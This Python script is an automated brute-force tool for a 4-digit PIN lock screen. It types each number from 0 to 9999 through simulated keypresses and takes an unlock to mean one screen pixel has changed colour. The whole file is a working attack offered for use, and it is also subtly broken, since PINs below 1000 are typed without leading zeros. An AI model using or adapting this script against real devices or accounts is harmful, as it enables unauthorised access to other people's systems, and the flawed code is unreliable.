import time
import keyboard
import pyautogui
from  datetime import  datetime

class PinEntrySimulator:
    def __init__(self):
        self.pin_length = 4
        self.current_pin = 0

        self.attempt_log = []
        self.typing_speed = 0.2

    def turn_pin_to_key(self,pin_number):
        pin_str = str(pin_number)

        return list(pin_str)

    def simulate_typing(self,pin_number):
        digits = self.turn_pin_to_key(pin_number)

        print(f"Trying PIN: {''.join(digits)}")

        for digit in digits:
            keyboard.press(digit)
            time.sleep(self.typing_speed)
            keyboard.release(digit)
            time.sleep(0.05)

        keyboard.press('Enter')
        time.sleep(0.1)
        keyboard.release('Enter')

    def check_if_unlocked(self):

        screenshot = pyautogui.screenshot()

        pixel_color = screenshot.getpixel((100,100))

        if pixel_color == (0,125,255):
            return False #We are still Closed

        return True #We are in

    def brute_force_attack(self):

        print("PIN ATTACKER INITIALIZING....\n")
        print(f"TARGET: {self.pin_length}- DIGITAL PIN")
        print(f"TOTAL COMBINATIONS: {10**self.pin_length}")
        print("STARTING ATTACK...\n")

        total_pins = 10**self.pin_length

        for pin in range(total_pins):
            self.simulate_typing(pin)

            time.sleep(0.5)

            if self.check_if_unlocked():
                print(f"\n**PIN FOUND: {str(pin).zfill(4)}***")
                print(f"ATTEMPTS: {pin + 1}")
                return pin

            self.attempt_log.append({
                'pin': str(pin).zfill(4),
                'time': datetime.now(),
                'success': False
            })

            if pin % 100 == 0:
                print(f"Progress: {pin + 1}/{total_pins} Attempts")

        print("PIN NOT FOUND **Exhausted COMBINATIONS**")
        return None

if __name__ == "__main__":
    attacker = PinEntrySimulator()

    print("Starting in 5 Seconds...\n")
    print("MAKE SURE YOU ARE OKAY WITH THIS!")

    time.sleep(5)

    attacker.brute_force_attack()